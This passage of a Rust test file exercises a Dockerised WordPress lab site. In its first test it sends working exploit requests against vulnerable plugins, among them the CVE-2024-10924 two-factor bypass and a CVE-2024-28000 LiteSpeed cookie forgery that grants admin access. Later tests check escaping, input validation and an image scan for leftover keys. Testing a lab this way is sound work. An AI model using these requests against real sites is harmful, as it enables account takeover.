         &eael-resetpassword-nonce={nonce}&eael-pass1=Check-7f3a91c2&eael-pass2=Check-7f3a91c2\
         &rp_login=newsletter"
    );
    let reset = request(
        addr,
        "POST",
        "/wp-admin/admin-ajax.php",
        &[("Content-Type", "application/x-www-form-urlencoded")],
        form.as_bytes(),
    )
    .await;
    assert!(
        reset.body.contains("Your password has been reset."),
        "{} {}",
        reset.status,
        reset.body
    );
    assert!(
        login(addr, "newsletter", "Check-7f3a91c2")
            .await
            .logged_in()
    );
    assert!(
        !login(addr, "newsletter", "newsletter-2022")
            .await
            .logged_in()
    );

    // CVE-2024-10924, Really Simple Security 9.0.0 to 9.1.1.1
    // (https://nvd.nist.gov/vuln/detail/CVE-2024-10924): skipping the two-factor onboarding
    // signs in any user, whatever the login nonce says.
    let bypass = request(
        addr,
        "POST",
        "/?rest_route=/reallysimplessl/v1/two_fa/skip_onboarding",
        &[("Content-Type", "application/json")],
        format!(r#"{{"user_id":{subscriber},"login_nonce":"nope","redirect_to":"/"}}"#).as_bytes(),
    )
    .await;
    assert_eq!(bypass.status, 200, "{}", bypass.body);
    assert!(
        bypass.cookies().contains("wordpress_logged_in_")
            && bypass.cookies().contains("=newsletter"),
        "{}",
        bypass.cookies()
    );

    // CVE-2024-28000, LiteSpeed Cache up to 6.3.0.1
    // (https://nvd.nist.gov/vuln/detail/CVE-2024-28000): whoever holds the role-simulation hash
    // is whoever the cookie says. The flaw is that the hash is six characters from a weak
    // generator; the check reads it from the database instead of guessing it.
    let hash = sql(
        &twin,
        "SELECT option_value FROM wp_options WHERE option_name='litespeed.router.hash'",
    );
    assert_eq!(hash.len(), 6, "{hash}");
    let route = "/?rest_route=/wp/v2/users/me";
    assert_eq!(get(addr, route).await.status, 401);
    let as_admin = request(
        addr,
        "GET",
        route,
        &[(
            "Cookie",
            &format!("litespeed_role=1; litespeed_hash={hash}"),
        )],
        b"",
    )
    .await;
    assert_eq!(as_admin.status, 200, "{}", as_admin.body);
    assert!(
        as_admin.body.contains("\"slug\":\"nwt_admin\""),
        "{}",
        as_admin.body
    );

    // The other site still holds.
    assert!(
        login(addr, "nwt_admin", "Northwind-WP-2026!")
            .await
            .logged_in()
    );
    twins.shutdown().await;
}

/// Quotes and backslashes reach the visitor as the persona has them: a tagline, date and time
/// formats with escaped letters, a name and a password.
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn a_persona_is_served_as_written() {
    if !available() {
        return;
    }
    let _one = STACK.lock().await;
    let lab = Lab::new();
    let Some(driver) = lab.driver() else {
        eprintln!("SKIPPED docker_wordpress: the uplink subnet is taken");
        return;
    };
    let obs = Arc::new(RecordingObserver::default());
    let password = r#"pa'ss "w\ord"#;
    let mut kind = wordpress_kind("");
    persona(&mut kind, |site| {
        site["title"] = r#"Northwind "Trading" & Co\d"#.into();
        site["tagline"] = r#"Portugal's "best" coffee \o/"#.into();
        site["date_format"] = r"j \d\e F \d\e Y".into();
        site["time_format"] = r"G\hi".into();
        site["admin"]["name"] = "Siobh\u{e1}n O'Brien".into();
        site["admin"]["password"] = password.into();
        site["admin"]["email"] = "o'brien@northwind-trading.example".into();
        site["uploads"]
            .as_array_mut()
            .expect("uploads")
            .push(serde_json::json!({
                "path": "2022/11/shop-front.png",
                "date": "2022-11-04 15:30:00",
                "title": "Shop's front",
                "base64": PICTURE,
            }));
    });
    let twins = pool(driver.clone(), kind, obs.clone());
    assert_eq!(twins.maintain().await.created, 1, "{:#?}", obs.events());
    let lease = twins.acquire(&wordpress(), "s1").await.expect("lease");
    let addr = endpoint(&lease);
    let twin = driver.objects(lease.twin_id()).twin_container;

    // Stored as WordPress's settings form stores them, not escaped a second time.
    let options = sql(
        &twin,
        "SELECT option_value FROM wp_options WHERE option_name IN \
         ('blogdescription','date_format','time_format') ORDER BY option_name",
    );
    assert_eq!(
        options,
        "Portugal&#039;s &quot;best&quot; coffee \\o/\nj \\d\\e F \\d\\e Y\nG\\hi"
    );
    let home = get(addr, "/").await;
    assert!(
        home.body.contains(
            r"<title>Northwind &quot;Trading&quot; &amp; Co\d - Portugal&#039;s &quot;best&quot; coffee \o/</title>"
        ),
        "{}",
        home.body
    );
    let post = get(addr, "/2024/01/meet-us-at-the-london-coffee-festival/").await;
    assert!(post.body.contains("30 de January de 2024"), "{}", post.body);
    assert!(
        post.body.contains("1 de February de 2024 at 15h03"),
        "{}",
        post.body
    );
    assert!(login(addr, "nwt_admin", password).await.logged_in());

    // A picture and what WordPress made of it carry the upload's time, and its GUID is its
    // address.
    let items = media(addr).await;
    assert_eq!(items.len(), 2);
    for (guid, source) in &items {
        assert_eq!(guid, source);
    }
    for name in ["shop-front.png", "shop-front-150x150.png"] {
        assert_eq!(
            modified(addr, &format!("/wp-content/uploads/2022/11/{name}")).await,
            "Fri, 04 Nov 2022 15:30:00 GMT",
            "{name}"
        );
    }
    let listing = get(addr, "/wp-content/uploads/").await;
    assert!(
        listing.body.contains("2022-11-04 15:30"),
        "{}",
        listing.body
    );
    twins.shutdown().await;
}

/// A persona the twin refuses ends the creation when the twin ends, not after `ready_ms`
/// (240 s here), and run by hand the image says which field it was.
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn a_refused_persona_fails_at_once_and_names_the_field() {
    if !available() {
        return;
    }
    let _one = STACK.lock().await;
    let lab = Lab::new();
    let Some(driver) = lab.driver() else {
        eprintln!("SKIPPED docker_wordpress: the uplink subnet is taken");
        return;
    };
    let obs = Arc::new(RecordingObserver::default());
    let mut kind = wordpress_kind("");
    persona(&mut kind, |site| {
        site["installed"] = "2019-02-29 10:00:00".into();
    });
    let BackendSpec::Docker(d) = &kind.spec.backend else {
        panic!("a docker kind")
    };
    let site = format!("SITE={}", d.env["SITE"]);
    let twins = pool(driver, kind, obs.clone());
    let started = std::time::Instant::now();
    assert_eq!(twins.maintain().await.created, 0);
    let took = started.elapsed();
    let detail = obs
        .events()
        .into_iter()
        .find_map(|r| match r.event {
            TwinEvent::TwinCreateFailed { detail, .. } => Some(detail),
            _ => None,
        })
        .expect("a failed creation");
    assert!(
        detail.starts_with("the twin ended before it was ready"),
        "{detail}"
    );
    assert!(took < Duration::from_secs(150), "{took:?}");
    twins.shutdown().await;

    let name = lab.name("persona-check");
    let label = format!("rsh-twin.test={}", lab.instance);
    let (ok, said) = docker(&[
        "run",
        "--name",
        &name,
        "--label",
        &label,
        "--network",
        "none",
        "--ulimit",
        "core=1:1",
        "-e",
        &site,
        &twin_image(),
    ]);
    assert!(!ok, "{said}");
    assert!(
        said.contains("site: SITE.installed: not a date and time"),
        "{said}"
    );
}

/// Nothing of a persona, key or configuration is baked into the image.
#[test]
fn the_image_holds_no_secret() {
    if !available() {
        return;
    }
    let image = twin_image();
    let config = run(&[
        "image",
        "inspect",
        "--format",
        "{{json .Config.Env}}",
        &image,
    ]);
    assert!(!config.contains("SITE"), "{config}");
    let history = run(&[
        "history",
        "--no-trunc",
        "--format",
        "{{.CreatedBy}}",
        &image,
    ]);
    let found = run(&[
        "run",
        "--rm",
        "--network",
        "none",
        "--ulimit",
        "core=1:1",
        "--entrypoint",
        "/bin/sh",
        &image,
        "-c",
        // A wp-config.php, a private key, a key directory, and the persona's words anywhere.
        "find / -xdev -name wp-config.php; ls -A /etc/ssl/private; \
         grep -rIl -e '^-----BEGIN [A-Z ]*PRIVATE KEY-----' /etc /usr/local /usr/share/wordpress-dist /var 2>/dev/null; \
         grep -rIl -e 'Northwind' -e 'newsletter-2022' /etc /usr/local /usr/share/wordpress-dist /var /root /home 2>/dev/null; \
         true",
    ]);
    assert_eq!(found, "");
    // No database is left where the start puts the site's own.
    let database = run(&[
        "run",
        "--rm",
        "--network",
        "none",
        "--ulimit",
        "core=1:1",
        "--entrypoint",
        "/bin/ls",
        &image,
        "-A",
        "/var/lib/mysql",
    ]);
    assert_eq!(database, "");
    for word in ["Northwind", "PRIVATE KEY"] {
        assert!(!history.contains(word), "{history}");
    }
}
